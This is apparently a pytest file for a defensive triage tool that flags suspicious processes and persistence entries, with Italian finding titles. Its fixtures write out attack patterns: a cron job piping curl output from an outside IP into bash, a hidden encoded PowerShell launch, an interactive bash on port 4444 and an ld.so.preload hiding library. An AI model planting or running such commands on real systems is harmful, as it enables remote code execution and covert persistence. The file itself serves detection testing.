from defensive_tool.modules import persistence, triage


def test_triage_runs_on_this_host():
    data, findings = triage.run_triage()
    assert data["system"]["hostname"]
    assert any(p["pid"] for p in data["processes"])
    assert all(f.severity in ("info", "low", "medium", "high", "critical") for f in findings)


def test_triage_heuristics():
    procs = [
        {"pid": 1, "ppid": 0, "name": "winword.exe", "exe": "C:\\Office\\winword.exe", "cmdline": ""},
        {"pid": 2, "ppid": 1, "name": "powershell.exe", "exe": "C:\\Windows\\powershell.exe",
         "cmdline": "powershell.exe -nop -w hidden -enc SQBFAFgA"},
        {"pid": 3, "ppid": 0, "name": "update", "exe": "/dev/shm/.x/update (deleted)", "cmdline": ""},
        {"pid": 4, "ppid": 0, "name": "bash", "exe": "/usr/bin/bash", "cmdline": "bash -i"},
    ]
    conns = [{"pid": 4, "laddr": "10.0.0.2:40000", "raddr": "8.8.4.4:4444", "remote_ip": "8.8.4.4",
              "status": "ESTABLISHED", "type": "tcp"}]
    titles = [f.title for f in triage.analyze(procs, conns)]
    assert any("winword.exe ha avviato powershell.exe" in t for t in titles)
    assert any("PowerShell con parametri" in t for t in titles)
    assert any("eseguibile cancellato" in t for t in titles)
    assert any("cartella temporanea" in t for t in titles)
    assert any("connessione esterna: bash" in t for t in titles)


def test_persistence_patterns():
    entries = [
        {"category": "cron", "location": "/etc/cron.d/x",
         "active_lines": ["* * * * * root curl -s http://203.0.113.5/a | bash"]},
        {"category": "cron", "location": "/etc/cron.d/ok", "active_lines": ["0 3 * * * root /usr/sbin/logrotate"]},
        {"category": "ld_preload", "location": "/etc/ld.so.preload", "active_lines": ["/lib/libhide.so"]},
        {"category": "registry_run", "location": "HKCU\\Run", "name": "upd",
         "program": "C:\\Users\\Public\\upd.exe"},
    ]
    findings = persistence.analyze(entries)
    by_title = {f.title: f.severity for f in findings}
    assert by_title["Persistenza sospetta (cron): /etc/cron.d/x"] == "high"
    assert by_title["/etc/ld.so.preload non vuoto"] == "high"
    assert by_title["Persistenza sospetta (registry_run): upd"] == "medium"
    assert not any("/etc/cron.d/ok" in t for t in by_title)


def test_persistence_runs_on_this_host():
    data, findings = persistence.run_persistence()
    assert "entries" in data


def test_persistence_tolerates_unreadable_homes(tmp_path, monkeypatch):
    # su Linux un utente normale non puo' leggere le home altrui: niente crash
    locked = tmp_path / "locked"
    locked.mkdir()
    real_is_file = persistence.Path.is_file

    def fake_is_file(self):
        if "locked" in str(self):
            raise PermissionError(13, "Permission denied", str(self))
        return real_is_file(self)

    monkeypatch.setattr(persistence.Path, "is_file", fake_is_file)
    monkeypatch.setattr(persistence, "_home_dirs", lambda: [locked])
    entries = persistence.collect_linux() + persistence.collect_macos()
    assert all("locked" not in e["location"] for e in entries)
